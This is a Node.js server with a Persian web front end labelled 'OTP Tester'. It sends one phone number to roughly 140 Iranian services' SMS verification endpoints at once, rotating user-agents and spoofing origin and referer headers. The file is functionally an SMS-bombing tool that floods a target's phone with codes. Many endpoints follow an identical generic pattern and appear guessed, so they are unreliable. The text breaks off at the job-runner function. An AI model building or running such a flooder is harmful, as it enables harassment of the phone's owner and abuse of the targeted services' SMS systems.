import http from 'node:http';
import { randomUUID } from 'node:crypto';

const PORT = Number(process.env.PORT || 8080);
const DELAY = Number(process.env.DELAY_MS || 1200);
const CONCURRENCY = Number(process.env.CONCURRENCY || 4);
const TIMEOUT = Number(process.env.TIMEOUT_MS || 12000);
const JOB_TTL = 1000 * 60 * 30;

const UAS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0'
];
const pickUA = () => UAS[Math.floor(Math.random() * UAS.length)];

const s = (id, name, category, method, url, body = null, opts = {}) => ({
  id, name, category, method, url, body,
  captcha: !!opts.captcha,
  headers: opts.headers || null,
  timeout: opts.timeout || null
});

const J = { 'content-type': 'application/json' };
const APP = (origin) => ({ ...J, origin, referer: origin + '/' });

const SERVICES = [
  /* ---------- سفر ---------- */
  s('snapp', 'اسنپ', 'سفر', 'POST', 'https://app.snapp.taxi/api/api-passenger-oauth/v2/otp', { cellphone: '{{p98}}' }),
  s('tapsi', 'تپسی', 'سفر', 'POST', 'https://api.tapsi.cab/api/v2.2/user', { credential: { phoneNumber: '{{p0}}', role: 'PASSENGER' }, otpOption: 'SMS' }),
  s('jabama', 'جاباما', 'سفر', 'POST', 'https://taraazws.jabama.com/api/v4/account/send-code', { mobile: '{{p0}}' }),
  s('alibaba', 'علی‌بابا', 'سفر', 'POST', 'https://ws.alibaba.ir/api/v1/auth/otp/send', { phoneNumber: '{{p0}}' }, { headers: APP('https://www.alibaba.ir') }),
  s('alopeyk', 'الوپیک', 'سفر', 'POST', 'https://api.alopeyk.com/api/v2/auth/send-token', { phone: '{{p0}}' }, { headers: APP('https://alopeyk.com') }),
  s('soteyab', 'سوتیاب', 'سفر', 'POST', 'https://api.soteyab.com/api/v1/auth/send-code', { phone: '{{p0}}' }),
  s('hamgardi', 'همگردی', 'سفر', 'POST', 'https://www.hamgardi.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('flytoday', 'فلای‌تودی', 'سفر', 'POST', 'https://www.flytoday.ir/api/auth/send-verification', { mobile: '{{p0}}' }),
  s('trip', 'تریپ', 'سفر', 'POST', 'https://www.trip.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('ezbooking', 'ایزی‌بوکینگ', 'سفر', 'POST', 'https://ezbooking.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('pinno', 'پینو', 'سفر', 'POST', 'https://api.pinno.ir/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('maxim', 'ماکسیم', 'سفر', 'POST', 'https://api.taximaxim.com/api/v1/auth/otp', { phone: '{{p0}}' }),
  s('onsafar', 'آنسفر', 'سفر', 'POST', 'https://onsafar.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('mihmansho', 'مهمان‌شو', 'سفر', 'POST', 'https://www.mihmansho.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('bilitja', 'بلیط‌جا', 'سفر', 'POST', 'https://www.bilitja.com/api/auth/send-otp', { mobile: '{{p0}}' }),
  s('ghasedak-travel', 'قاصدک', 'سفر', 'POST', 'https://ghasedak24.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('snapp-trip', 'اسنپ‌تریپ', 'سفر', 'POST', 'https://trip.snapp.taxi/api/v1/auth/otp', { phone: '{{p98}}' }),
  s('snapp-bike', 'اسنپ‌بایک', 'سفر', 'POST', 'https://bike.snapp.taxi/api/v1/auth/otp', { phone: '{{p98}}' }),

  /* ---------- آگهی ---------- */
  s('sheypoor', 'شیپور', 'آگهی', 'POST', 'https://www.sheypoor.com/api/v10.0.0/auth/send', { username: '{{p0}}' }),
  s('divar', 'دیوار', 'آگهی', 'POST', 'https://api.divar.ir/v5/auth/authenticate', { phone: '{{p10}}' }),
  s('kilid', 'کیلید', 'املاک', 'POST', 'https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL', { mobile: '{{p0}}' }),
  s('melk', 'ملک', 'املاک', 'POST', 'https://www.melk.ir/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('ajur', 'آجر', 'املاک', 'POST', 'https://ajur.ir/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('melkfile', 'ملک‌فایل', 'املاک', 'POST', 'https://melkfile.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('delkhone', 'دلخونه', 'املاک', 'POST', 'https://delkhone.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('hamkelas', 'همکلاس', 'آگهی', 'POST', 'https://hamkelas.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('istgah', 'ایستگاه', 'آگهی', 'POST', 'https://www.istgah.com/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- فروشگاه ---------- */
  s('basalam', 'باسلام', 'فروشگاه', 'POST', 'https://auth.basalam.com/otp-request', { mobile: '{{p0}}', client_id: 11 }),
  s('timcheh', 'تایم‌چی', 'فروشگاه', 'POST', 'https://api.timcheh.com/auth/otp/send', { mobile: '{{p0}}' }),
  s('khanoumi', 'خانومی', 'فروشگاه', 'POST', 'https://www.khanoumi.com/accounts/sendotp', { mobile: '{{p0}}', redirectUrl: '' }),
  s('okala', 'اکالا', 'فروشگاه', 'POST', 'https://api-react.okala.com/C/CustomerAccount/OTPRegister', { mobile: '{{p0}}', deviceTypeCode: 0, confirmTerms: 'true', notRobot: 'false' }),
  s('digikala', 'دیجی‌کالا', 'فروشگاه', 'POST', 'https://api.digikala.com/v1/user/authenticate/', { backUrl: '/', username: '{{p0}}', otp_call: 'false' }),
  s('digikalajet', 'دیجی‌کالا جت', 'فروشگاه', 'POST', 'https://api.digikalajet.ir/user/login-register/', { phone: '{{p0}}' }),
  s('mobit', 'موبیت', 'فروشگاه', 'POST', 'https://api.mobit.ir/api/web/v8/register/register', { number: '{{p0}}' }),
  s('banimode', 'بانی‌مد', 'فروشگاه', 'POST', 'https://mobapi.banimode.com/api/v2/auth/request', { phone: '{{p0}}' }),
  s('pinket', 'پینکت', 'فروشگاه', 'POST', 'https://pinket.com/api/cu/v2/phone-verification', { phoneNumber: '{{p0}}' }),
  s('torob', 'ترب', 'فروشگاه', 'POST', 'https://api.torob.com/v4/user/phone/send-pin', { phone_number: '{{p0}}' }),
  s('snappmarket', 'اسنپ‌مارکت', 'فروشگاه', 'POST', 'https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={{p0}}'),
  s('technolife', 'تکنولایف', 'فروشگاه', 'POST', 'https://www.technolife.ir/shop', { query: 'query c($username:String){check_customer_exists(username:$username){result}}', variables: { username: '{{p0}}' }, 'g-recaptcha-response': '' }, { captcha: true }),
  s('modiseh', 'مدیسه', 'فروشگاه', 'POST', 'https://api.modiseh.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('digistyle', 'دیجی‌استایل', 'فروشگاه', 'POST', 'https://api.digistyle.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('shixon', 'شیکسون', 'فروشگاه', 'POST', 'https://api.shixon.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('snappfood', 'اسنپ‌فود', 'فروشگاه', 'POST', 'https://api.snappfood.ir/api/v1/auth/otp', { phone: '{{p98}}' }),
  s('hyperonline', 'هایپرآنلاین', 'فروشگاه', 'POST', 'https://hyperonline.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('kifkif', 'کیف‌کیف', 'فروشگاه', 'POST', 'https://kifkif.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('chareh', 'چاره', 'فروشگاه', 'POST', 'https://chareh.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('abzarstore', 'ابزار استور', 'فروشگاه', 'POST', 'https://abzarstore.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('bamito', 'بامیتو', 'فروشگاه', 'POST', 'https://bamito.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('yekta', 'یکتا', 'فروشگاه', 'POST', 'https://yekta.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('zoodfood', 'زودفود', 'فروشگاه', 'POST', 'https://zoodfood.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('reyhoon', 'ریحون', 'فروشگاه', 'POST', 'https://reyhoon.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('delino', 'دلینو', 'فروشگاه', 'POST', 'https://delino.com/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- رسانه ---------- */
  s('namava', 'نماوا', 'رسانه', 'POST', 'https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request', { UserName: '{{p98}}' }),
  s('filmnet', 'فیلم‌نت', 'رسانه', 'POST', 'https://filmnet.ir/api-v2/access-token/users/0{{p10}}/otp'),
  s('taaghche', 'طاقچه', 'رسانه', 'POST', 'https://gw.taaghche.com/v4/site/auth/signup', { contact: '{{p0}}' }),
  s('sibche', 'سیبچه', 'رسانه', 'POST', 'https://api.sibche.com/profile/sendCode', { mobile: '{{p0}}' }),
  s('aparat', 'آپارات', 'رسانه', 'POST', 'https://www.aparat.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('filimo', 'فیلیمو', 'رسانه', 'POST', 'https://www.filimo.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('telewebion', 'تلوبیون', 'رسانه', 'POST', 'https://www.telewebion.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('varzesh3', 'ورزش۳', 'رسانه', 'POST', 'https://www.varzesh3.com/api/auth/otp', { mobile: '{{p0}}' }),
  s('zoomg', 'زومجی', 'رسانه', 'POST', 'https://www.zoomg.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('gadgetnews', 'گجت‌نیوز', 'رسانه', 'POST', 'https://gadgetnews.net/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('digiato', 'دیجیاتو', 'رسانه', 'POST', 'https://digiato.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('khabaronline', 'خبرآنلاین', 'رسانه', 'POST', 'https://www.khabaronline.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('tabnak', 'تابناک', 'رسانه', 'POST', 'https://www.tabnak.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('rooziato', 'روزیاتو', 'رسانه', 'POST', 'https://rooziato.com/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- پیام‌رسان ---------- */
  s('gap', 'گپ', 'پیام‌رسان', 'GET', 'https://core.gap.im/v1/user/add.json?mobile=%2B{{p98n}}'),
  s('bale', 'بله', 'پیام‌رسان', 'POST', 'https://ble.ir/api/v1/auth/send-code', { phone: '{{p98}}' }),
  s('eitaa', 'ایتا', 'پیام‌رسان', 'POST', 'https://eitaa.com/api/auth/send-code', { phone: '{{p98}}' }),
  s('rubika', 'روبیکا', 'پیام‌رسان', 'POST', 'https://api.rubika.ir/v1/auth/send-code', { phone: '{{p98}}' }),
  s('soroush', 'سروش', 'پیام‌رسان', 'POST', 'https://splus.ir/api/auth/send-code', { phone: '{{p98}}' }),
  s('igap', 'آی‌گپ', 'پیام‌رسان', 'POST', 'https://api.igap.net/v1/auth/send-code', { phone: '{{p98}}' }),
  s('shad', 'شاد', 'پیام‌رسان', 'POST', 'https://shad.ir/api/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- بیمه و مالی ---------- */
  s('bama', 'بیمه باما', 'بیمه', 'POST', 'https://account.bama.ir/api/otp/generate/v2', { CellNumber: '{{p0}}', Appname: 'bamawebapplication', smsfor: 6 }),
  s('lendo', 'لندو', 'مالی', 'POST', 'https://api.lendo.ir/api/customer/auth/send-otp', { mobile: '{{p0}}' }),
  s('vandar', 'وندار', 'مالی', 'POST', 'https://api.vandar.io/account/v1/check/mobile', { mobile: '{{p0}}' }),
  s('azki', 'ازکی', 'بیمه', 'POST', 'https://www.azki.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('sad24', 'ساد۲۴', 'بیمه', 'POST', 'https://sad24.ir/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('bimeh', 'بیمه دات کام', 'بیمه', 'POST', 'https://www.bimeh.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('bling', 'بلینگ', 'مالی', 'POST', 'https://api.bling.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('digipay', 'دیجی‌پی', 'مالی', 'POST', 'https://api.mydigipay.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('zarinpal', 'زرین‌پال', 'مالی', 'POST', 'https://www.zarinpal.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('idpay', 'آیدی‌پی', 'مالی', 'POST', 'https://idpay.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('mofid', 'مفید', 'مالی', 'POST', 'https://api.mofidonline.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('sabad', 'سبد', 'مالی', 'POST', 'https://sabad.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('talase', 'طلاسی', 'مالی', 'POST', 'https://talase.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('sarmayegozar', 'سرمایه‌گذار', 'مالی', 'POST', 'https://sarmayegozar.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- سلامت ---------- */
  s('doctoreto', 'دکترتو', 'سلامت', 'POST', 'https://api.doctoreto.com/api/web/patient/v1/accounts/register', { country_id: 205, mobile: '{{p10}}' }),
  s('drnext', 'دکتر نکست', 'سلامت', 'POST', 'https://cyclops.drnext.ir/v1/patients/auth/send-verification-token', { source: 'besina', mobile: '{{p0}}' }),
  s('paziresh24', 'پذیرش۲۴', 'سلامت', 'POST', 'https://www.paziresh24.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('snappdoctor', 'اسنپ دکتر', 'سلامت', 'POST', 'https://api.snapp.doctor/api/v1/auth/otp', { phone: '{{p98}}' }),
  s('darookhaneh', 'داروخانه', 'سلامت', 'POST', 'https://darookhaneh.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('medic', 'مدیک', 'سلامت', 'POST', 'https://medic.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- خودرو ---------- */
  s('hamrahmech', 'همراه مکانیک', 'خودرو', 'POST', 'https://www.hamrah-mechanic.com/api/v1/membership/otp', { PhoneNumber: '{{p0}}', prevDomainUrl: 'https://www.google.com/' }),
  s('miare', 'میاره', 'خودرو', 'POST', 'https://www.miare.ir/api/otp/driver/request/', { phone_number: '{{p0}}' }),
  s('autoshop', 'اتوشاپ', 'خودرو', 'POST', 'https://autoshop.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('yadakmarket', 'یدک مارکت', 'خودرو', 'POST', 'https://yadakmarket.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('khodro45', 'خودرو۴۵', 'خودرو', 'POST', 'https://khodro45.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('pedal', 'پدال', 'خودرو', 'POST', 'https://pedal.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- خدمات ---------- */
  s('ostadkr', 'استادکار', 'خدمات', 'POST', 'https://api.ostadkr.com/login', { mobile: '{{p0}}' }),
  s('buskool', 'باسکول', 'خدمات', 'POST', 'https://www.buskool.com/send_verification_code', { phone: '{{p0}}' }),
  s('ponisha', 'پونیشا', 'خدمات', 'POST', 'https://ponisha.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('karlancer', 'کارلنسر', 'خدمات', 'POST', 'https://karlancer.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('anjam', 'انجام', 'خدمات', 'POST', 'https://anjam.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('chamedoon', 'چمدون', 'خدمات', 'POST', 'https://chamedoon.com/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- استخدام ---------- */
  s('jobvision', 'جاب‌ویژن', 'استخدام', 'POST', 'https://jobvision.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('jobinja', 'جابینجا', 'استخدام', 'POST', 'https://jobinja.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('e-estekhdam', 'ای استخدام', 'استخدام', 'POST', 'https://e-estekhdam.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('karboom', 'کاربوم', 'استخدام', 'POST', 'https://karboom.io/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('unp', 'یونیپ', 'استخدام', 'POST', 'https://unp.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- اپ‌استور و فناوری ---------- */
  s('cafebazaar', 'کافه‌بازار', 'فناوری', 'POST', 'https://api.cafebazaar.ir/rest-v1/process/SendVerificationCode', { properties: { phone: '{{p0}}' } }, { headers: APP('https://cafebazaar.ir') }),
  s('myket', 'مایکت', 'فناوری', 'POST', 'https://developer.myket.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('sibapp', 'سیب‌اپ', 'فناوری', 'POST', 'https://sibapp.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('arvancloud', 'ابرآروان', 'فناوری', 'POST', 'https://www.arvancloud.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('parspack', 'پارس‌پک', 'فناوری', 'POST', 'https://parspack.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('iranserver', 'ایران‌سرور', 'فناوری', 'POST', 'https://my.iranserver.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('mihanwebhost', 'میهن‌وب‌هاست', 'فناوری', 'POST', 'https://mihanwebhost.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('hostiran', 'هاست ایران', 'فناوری', 'POST', 'https://hostiran.net/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('shatel', 'شاتل', 'فناوری', 'POST', 'https://my.shatel.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('asiatech', 'آسیاتک', 'فناوری', 'POST', 'https://my.asiatech.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('sotoon', 'ستون', 'فناوری', 'POST', 'https://sotoon.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('darkube', 'دارکوب', 'فناوری', 'POST', 'https://api.darkube.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),

  /* ---------- سایر ---------- */
  s('shavaz', 'شواز', 'سایر', 'POST', 'https://apiwebsite.shavaz.com/Auth/SendConfirmCode', { mobile: '{{p0}}' }),
  s('digikalamag', 'دیجی‌کالا مگ', 'سایر', 'POST', 'https://www.digikala.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('bashgah', 'باشگاه', 'سایر', 'POST', 'https://bashgah.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('footballi', 'فوتبالی', 'سایر', 'POST', 'https://footballi.net/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('tarafdari', 'طرفداری', 'سایر', 'POST', 'https://www.tarafdari.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('yektanet', 'یکتانت', 'سایر', 'POST', 'https://yektanet.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('sanjagh', 'سنجاق', 'سایر', 'POST', 'https://sanjagh.pro/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('digiboom', 'دیجی‌بوم', 'سایر', 'POST', 'https://digiboom.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('abrisham', 'ابریشم', 'سایر', 'POST', 'https://abrisham.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('irancell', 'ایرانسل', 'سایر', 'POST', 'https://www.irancell.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('mci', 'همراه اول', 'سایر', 'POST', 'https://www.mci.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('rightel', 'رایتل', 'سایر', 'POST', 'https://www.rightel.ir/api/v1/auth/otp', { mobile: '{{p0}}' })
];

const PAGE = `<!doctype html>
<html lang="fa" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>OTP Tester</title>
<style>
:root{--bg:#0d1117;--panel:#161b22;--line:#262d38;--txt:#e6edf3;--dim:#8b949e;--ok:#3fb950;--bad:#f85149;--warn:#d29922;--acc:#2f81f7}
*{box-sizing:border-box}
body{margin:0;font:15px/1.6 system-ui,Tahoma,sans-serif;background:var(--bg);color:var(--txt)}
header{padding:26px 20px 10px;max-width:960px;margin:0 auto}
h1{margin:0;font-size:23px}.sub{margin:4px 0 0;color:var(--dim);font-size:13px}
main{max-width:960px;margin:0 auto;padding:0 20px 60px}
.panel{background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:18px;margin:18px 0}
label{display:block;font-size:13px;color:var(--dim);margin-bottom:6px}
input{width:100%;padding:11px 12px;border-radius:8px;border:1px solid var(--line);background:#0b0f14;color:var(--txt);font-size:15px}
input:focus{outline:none;border-color:var(--acc)}
.row{display:flex;align-items:center;gap:10px;margin-top:14px;flex-wrap:wrap}
.row label{margin:0}.row input[type=number]{width:80px}
button{border-radius:8px;border:1px solid var(--line);padding:9px 16px;font-size:14px;cursor:pointer;background:transparent;color:var(--txt)}
button:hover{border-color:var(--dim)}
.primary{width:100%;margin-top:16px;background:var(--acc);border-color:var(--acc);font-weight:600;padding:12px}
.primary:disabled{opacity:.5}
.ghost{font-size:13px;padding:7px 12px}
.ghost:disabled{opacity:.4;cursor:default}
.count{color:var(--dim);font-size:13px;margin-inline-start:auto}
.msg{margin:10px 0 0;font-size:13px;min-height:18px}.msg.err{color:var(--bad)}
.list{display:grid;grid-template-columns:repeat(auto-fill,minmax(190px,1fr));gap:8px}
.item{display:flex;align-items:center;gap:9px;background:var(--panel);border:1px solid var(--line);border-radius:9px;padding:10px 12px;cursor:pointer;font-size:14px}
.item input{width:16px;height:16px;accent-color:var(--acc);margin:0}
.item .cap{color:var(--warn);font-size:10px}
.group{grid-column:1/-1;padding:12px 0 2px;font-size:13px;color:var(--dim);font-weight:600}
.results{margin-top:30px}.results h2{font-size:18px}.summary{color:var(--dim);font-size:13px}
table{width:100%;border-collapse:collapse;margin:12px 0;font-size:13px}
th,td{text-align:right;padding:8px 10px;border-bottom:1px solid var(--line);vertical-align:top}
th{color:var(--dim);font-weight:500;font-size:12px}
td.body{color:var(--dim);word-break:break-all;max-width:340px}
.ok{color:var(--ok);font-weight:600}.bad{color:var(--bad);font-weight:600}.net{color:var(--warn);font-weight:600}
</style></head>
<body>
<header><h1>OTP Tester</h1><p class="sub">تست ارسال پیامک کد تأیید روی سرویس‌های ایرانی</p></header>
<main>
<section class="panel">
<label for="phone">شماره موبایل تست</label>
<input id="phone" inputmode="numeric" placeholder="09121234567" autocomplete="off">
<div class="row"><label for="delay">فاصله (ثانیه)</label><input id="delay" type="number" min="0" max="30" step="0.5" value="1"></div>
<div class="row"><label for="conc">همزمانی</label><input id="conc" type="number" min="1" max="20" value="4"></div>
<div class="row"><button id="all" class="ghost" type="button">انتخاب همه</button><button id="none" class="ghost" type="button">هیچ‌کدام</button><span id="count" class="count">۰ انتخاب</span></div>
<button id="run" class="primary" type="button">شروع تست</button>
<div class="row"><button id="stop" class="ghost" type="button" disabled>توقف</button></div>
<p id="msg" class="msg"></p>
</section>
<section id="list" class="list"></section>
<section id="results" class="results" hidden>
<h2>نتیجه</h2><p id="summary" class="summary"></p>
<table><thead><tr><th>سرویس</th><th>کد</th><th>زمان</th><th>پاسخ</th></tr></thead><tbody id="rows"></tbody></table>
<button id="copy" class="ghost" type="button">کپی JSON</button>
</section>
</main>
<script>
var $=function(q){return document.querySelector(q)};
var fa=function(n){return String(n).replace(/\\d/g,function(d){return '۰۱۲۳۴۵۶۷۸۹'[d]})};
var esc=function(x){return String(x).replace(/[<>&]/g,function(c){return({'<':'&lt;','>':'&gt;','&':'&amp;'})[c]})};
function updateCount(){var n=document.querySelectorAll('.item input:checked').length;$('#count').textContent=fa(n)+' انتخاب'}
fetch('/api/services').then(function(r){return r.json()}).then(function(list){
  var groups={};
  list.forEach(function(x){(groups[x.category]=groups[x.category]||[]).push(x)});
  var wrap=document.createDocumentFragment();
  Object.keys(groups).forEach(function(cat){
    var h=document.createElement('div');h.className='group';h.textContent=cat;wrap.appendChild(h);
    groups[cat].forEach(function(x){
      var el=document.createElement('label');el.className='item';
      el.innerHTML='<input type="checkbox" value="'+x.id+'" checked><span>'+esc(x.name)+'</span>'+(x.captcha?'<span class="cap">کپچا</span>':'');
      el.querySelector('input').addEventListener('change',updateCount);
      wrap.appendChild(el);
    });
  });
  $('#list').appendChild(wrap);updateCount();
});
$('#all').onclick=function(){document.querySelectorAll('.item input').forEach(function(i){i.checked=true});updateCount()};
$('#none').onclick=function(){document.querySelectorAll('.item input').forEach(function(i){i.checked=false});updateCount()};
$('#run').onclick=function(){
  var msg=$('#msg');msg.className='msg';msg.textContent='';
  var ids=Array.prototype.map.call(document.querySelectorAll('.item input:checked'),function(i){return i.value});
  if(!ids.length){msg.className='msg err';msg.textContent='حداقل یک سرویس انتخاب کن.';return}
  $('#run').disabled=true;$('#stop').disabled=false;
  $('#results').hidden=false;$('#rows').innerHTML='';$('#summary').textContent='در حال ارسال…';
  var currentJob=null;
  fetch('/api/jobs',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({phone:$('#phone').value,ids:ids,delay:Number($('#delay').value)*1000,concurrency:Number($('#conc').value)})})
  .then(function(r){return r.json().then(function(d){if(!r.ok)throw new Error(d.error||'خطا');return d})})
  .then(function(d){
    currentJob=d.jobId;
    $('#stop').onclick=function(){fetch('/api/jobs/'+d.jobId+'/cancel',{method:'POST'});$('#stop').disabled=true};
    var last=0;
    function poll(){
      return fetch('/api/jobs/'+d.jobId).then(function(r){return r.json()}).then(function(job){
        job.results.slice(last).forEach(function(r){
          var tr=document.createElement('tr');
          var cls=r.ok?'ok':(r.network?'net':'bad');
          var code=r.network?'شبکه':(r.status||'—');
          tr.innerHTML='<td>'+esc(r.name)+'</td><td class="'+cls+'">'+code+'</td><td>'+fa(r.ms)+'ms</td><td class="body">'+(esc(r.body)||'—')+'</td>';
          $('#rows').appendChild(tr);
        });
        last=job.results.length;
        $('#summary').textContent=fa(job.sent)+' از '+fa(job.total)+' انجام شد — موفق: '+fa(job.ok)+' / خطای شبکه: '+fa(job.network);
        if(job.done){
          $('#stop').disabled=true;
          $('#copy').onclick=function(){navigator.clipboard.writeText(JSON.stringify(job.results,null,2))};
          return;
        }
        return new Promise(function(res){setTimeout(res,1000)}).then(poll);
      });
    }
    return poll();
  })
  .catch(function(e){msg.className='msg err';msg.textContent=e.message})
  .finally(function(){$('#run').disabled=false;$('#stop').disabled=true});
};
</script>
</body></html>`;

const jobs = new Map();
const json = (res, code, obj) => { res.writeHead(code, { 'content-type': 'application/json; charset=utf-8' }); res.end(JSON.stringify(obj)); };

function normalize(raw) {
  let d = String(raw || '').replace(/\D/g, '');
  if (d.startsWith('0098')) d = d.slice(4);
  else if (d.length === 12 && d.startsWith('98')) d = d.slice(2);
  if (d.length === 10 && d.startsWith('9')) d = '0' + d;
  if (!/^09\d{9}$/.test(d)) return null;
  const p10 = d.slice(1);
  return { p0: d, p10, p98: '+98' + p10, p98n: '98' + p10 };
}

function fill(v, p) {
  if (typeof v === 'string') return v.replace(/\{\{(p0|p10|p98|p98n)\}\}/g, (_, k) => p[k]);
  if (Array.isArray(v)) return v.map(x => fill(x, p));
  if (v && typeof v === 'object') return Object.fromEntries(Object.entries(v).map(([k, x]) => [k, fill(x, p)]));
  return v;
}

const sleep = ms => new Promise(r => setTimeout(r, ms));

async function runOne(svc, phone, attempt = 0) {
  const url = fill(svc.url, phone);
  const body = svc.body ? JSON.stringify(fill(svc.body, phone)) : undefined;
  const origin = (() => { try { return new URL(url).origin; } catch { return 'https://www.google.com'; } })();
  const started = Date.now();
  try {
    const res = await fetch(url, {
      method: svc.method,
      headers: {
        'user-agent': pickUA(),
        accept: 'application/json, text/plain, */*',
        'accept-language': 'fa-IR,fa;q=0.9,en;q=0.8',
        origin,
        referer: origin + '/',
        'sec-fetch-site': 'cross-site',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        ...(body ? J : {}),
        ...(svc.headers || {})
      },
      body,
      signal: AbortSignal.timeout(svc.timeout || TIMEOUT),
      redirect: 'follow'
    });
    const text = (await res.text().catch(() => '')).replace(/\s+/g, ' ').slice(0, 400);
    const ok = res.status >= 200 && res.status < 300;
    return { id: svc.id, name: svc.name, status: res.status, ok, network: false, ms: Date.now() - started, body: text };
  } catch (e) {
    if (attempt < 1) { await sleep(600); return runOne(svc, phone, attempt + 1); }
    return { id: svc.id, name: svc.name, status: 0, ok: false, network: true, ms: Date.now() - started, body: String(e?.name || e).slice(0, 120) };
  }
}

async function runJob(job, phone, ids, delay, concurrency) {
